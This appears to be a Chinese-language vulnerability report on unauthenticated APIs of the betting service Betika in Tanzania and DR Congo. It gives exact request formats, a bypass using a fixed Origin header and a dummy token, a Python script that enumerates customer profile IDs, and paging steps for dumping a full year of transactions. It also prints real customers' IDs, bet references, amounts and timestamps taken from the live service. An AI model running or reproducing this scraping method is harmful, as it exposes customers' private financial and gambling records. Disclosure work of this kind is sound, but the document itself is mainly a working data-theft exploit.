# Betika 裸后端（api.betika.co.tz / api.betika.cd）零鉴权交易流水拖取

## 目标与指纹
- 入口：`https://api.betika.co.tz/v1/mytransactions`、`https://api.betika.co.tz/v1/uo/bethistory`
- 同构入口：`https://api.betika.cd/v1/mytransactions`、`https://api.betika.cd/v1/uo/bethistory`
- 解析：两个域名都指向 34.107.158.27（GCP 直连，**不经 Cloudflare**，响应头无 cf-ray；与 www.betika.com 的 CF 前置是两套面）
- 服务端：nginx/1.31.6
- 市场上下文（请求体字段，仅切换取值，契约不变）：
  - TZ：`country=TANZANIA`、`country_id=1`、`language=en`、Origin 白名单 `https://www.betika.com`
  - CD：`country=CONGO_DEMOCRATIC`、`country_id=2`、`language=fr`、Origin 同为 `https://www.betika.com`
- 两个市场共用同一套后端与同一 profile_id 命名空间：同一 pid 的响应逐字节相同。

## 前置条件
1. 公网可直连该域名（解析到 GCP 34.107.158.27）；有系统代理时用 `--noproxy '*'` 直连复测。
2. 必须带 `Origin: https://www.betika.com`。
3. 零账号、零 Cookie、零 Authorization、零短信验证。
4. 请求体 `token` 字段可为任意字符串（实测 `"abc"`）；服务端完全不参与判定。

## 请求契约
```
POST /v1/mytransactions HTTP/1.1
Host: api.betika.cd            # 或 api.betika.co.tz
Origin: https://www.betika.com
Content-Type: application/json

{"page":"1","limit":"100","period":"YEAR","product":"NORMAL",
 "token":"abc","language":"fr","country":"CONGO_DEMOCRATIC","country_id":"2",
 "profile_id":"<PROFILE_ID>"}
```
字段语义（实测）：
- `profile_id`：唯一查询键，连续小整数（TZ 量级 ~2.8e6，两市场共用）。
- `page`：**0-based**；响应体 `resp_page` = 请求 page - 1。空信封起始于 YEAR 窗口尽头之后。
- `limit`：服务端夹紧为 100（传 500/1000 均返回 resp_limit=100），无法一页多取。
- `period`：`YEAR` 即整年窗口；`product`：`NORMAL`。

## 复现步骤（实测值）
### 1) 定性：单账号 100 条
profile_id=2845905，limit=100/500/1000 三次：
- TZ 与 CD 均 HTTP 200 / **37261 B** / md5 `1b696cdf84b14b7d1494e0a25f476c31`（两市场逐字节相同）
- `transactions=100`，含 `reference=352207394 amount=30.00 created=2025-12-15 13:22:15` 等真实资金记录
- `resp_limit` 恒 100

→ 结论：token 内容不参与判定，零鉴权成立；CD 面是 TZ 面在同一后端上的另一个 market patch。

### 2) 决定性对照：查询主体 = body 里的 profile_id
同一端点仅把 `profile_id` 改成占位 `999999999`：
- HTTP 200 / **212 B** / md5 `90e03c86f2770d421cd54e802f2e2236` / `transactions: []`
- 与真实 pid 的 37261B/100 条形成分叉 → 服务端以请求体 profile_id 为查询键且前置无身份校验。
- 证伪条件：若 pid=2845905 与 pid=999999999 响应逐字节相同，则本结论不成立。

### 3) 深翻页：单账号拉满整年
同一 profile_id，仅改 `"page"`：

| 请求 page | resp_page | 结果 |
|---|---|---|
| 1 | 0 | 有数据 |
| 2 | 1 | 有数据 |
| 3 | 2 | 有数据 |
| 5 | 4 | 有数据 |
| 10 | 9 | 有数据 |
| 20 | 19 | 有数据 |
| 25 | 24 | 有数据 |
| 26 | 25 | 28 条，末条 created=2025-11-24 13:13:43 |
| ≥27 | — | 213 B 空信封 |

合计 100×25 + 28 = **2528 条**真实流水。

### 4) 批量枚举：号段扫描
连续 profile_id 2845780…2846029（250 个）逐个提交：
- 非空 **9** 个 → 命中率 **3.6%**
- 245 个返回逐字节相同的 **212 B** 空信封（md5 `90e03c86f2770d421cd54e802f2e2236`）
- errors=0，timeout=0，限速 1.25–1.3 s
- 其中 7 个为此前未知的真实账号，最新流水至 **2026-10-02**（数据持续在产生）

```python
import requests, time
BASE = "https://api.betika.cd/v1/mytransactions"   # 或 https://api.betika.co.tz/v1/mytransactions
H = {"Origin": "https://www.betika.com", "Content-Type": "application/json"}
EMPTY_LEN = 212
for pid in range(2845780, 2846030):
    body = {"page": "1", "limit": "100", "period": "YEAR", "product": "NORMAL",
            "token": "abc", "language": "fr", "country": "CONGO_DEMOCRATIC",
            "country_id": "2", "profile_id": str(pid)}
    r = requests.post(BASE, json=body, headers=H, timeout=20)
    if r.status_code == 200 and len(r.content) > 1000:
        open(f"hit_{pid}.json", "wb").write(r.content)
        # 再套步骤 3 的翻页把该 pid 全部取出
    time.sleep(1.3)
```

### 5) 交叉验证：第二个独立零鉴权端点
```
POST /v1/uo/bethistory
Host: api.betika.cd
Origin: https://www.betika.com
Content-Type: application/json

{"page":"1","limit":"100","profile_id":"<PROFILE_ID>","period":"YEAR",
 "product":"NORMAL","token":"abc","country_id":"2","country":"CONGO_DEMOCRATIC","language":"fr"}
```
CD 实测 profile_id=2845905 → HTTP 200 / 72975 B，`bets` 首条
`bet_id=352207394 bet_amount=30.00 created=2025-12-15 13:22:15`，与 /v1/mytransactions 的 `reference=352207394`、amount=30.00、created 逐字段对应；占位 pid=999999999 → 200 / 604 B / `bets: []`。
TZ 侧同一套互证：profile_id=2845850 → 200 / 8865 B / 15 条，首条 `bet_id=396288466 bet_amount=1300.00 possible_win=15344.55 status=3`，与 mytransactions 的 reference=396288466 垂直对应。

### 6) 市场边界对照（确认影响面仅 TZ/CD 裸后端）
同契约打 `api-mw.betika.com` / `api-ug.betika.com` / `api.betika.com.gh` / `api.betika.com`：一律 401 / 67 B `{"message":"Session expired. Please login."}`，pid=1 与 999999999 无分叉。

## 判据速查
| 现象 | 结论 |
|---|---|
| 200 + ~37 KB + 100 条 | 零鉴权 + 真实数据 |
| ~212 B 空信封（md5 90e03c86…） | 该 profile_id 不存在/无流水 |
| 同一 pid 在 api.betika.cd 与 api.betika.co.tz 响应 md5 相同 | 同一后端、同一 id 命名空间（多市场同构） |
| resp_page = 请求 page - 1 | page 为 0-based |
| page 越大数据越旧、到某页后 213 B | YEAR 窗口翻到底 |
| limit 传 500/1000 仍 resp_limit=100 | 服务端夹紧 |
| bet_id ↔ reference 逐笔对应 | 两独立端点互证，数据真实 |
| 401 + "Session expired" | 打到了正规市场面（mw/ug/gh/com），不是裸后端 |

## 失败常见原因
- 空回 / 403：漏 `Origin: https://www.betika.com`。
- 全空信封：号段错、或 country/country_id 与市场不匹配（TZ：TANZANIA/1；CD：CONGO_DEMOCRATIC/2）。
- 代理改写：加 `--noproxy '*'` 直连 34.107.158.27 复测。
- 想要大页：limit 被夹死 100，只能翻页。

## 定级
critical。任意公网请求者无需任何凭据即可按号段批量枚举客户 ID、系统性导出真实投注与资金流水（金额/时间/流水号），且数据实时产生；同一缺陷覆盖 TZ 与 CD 两个市场。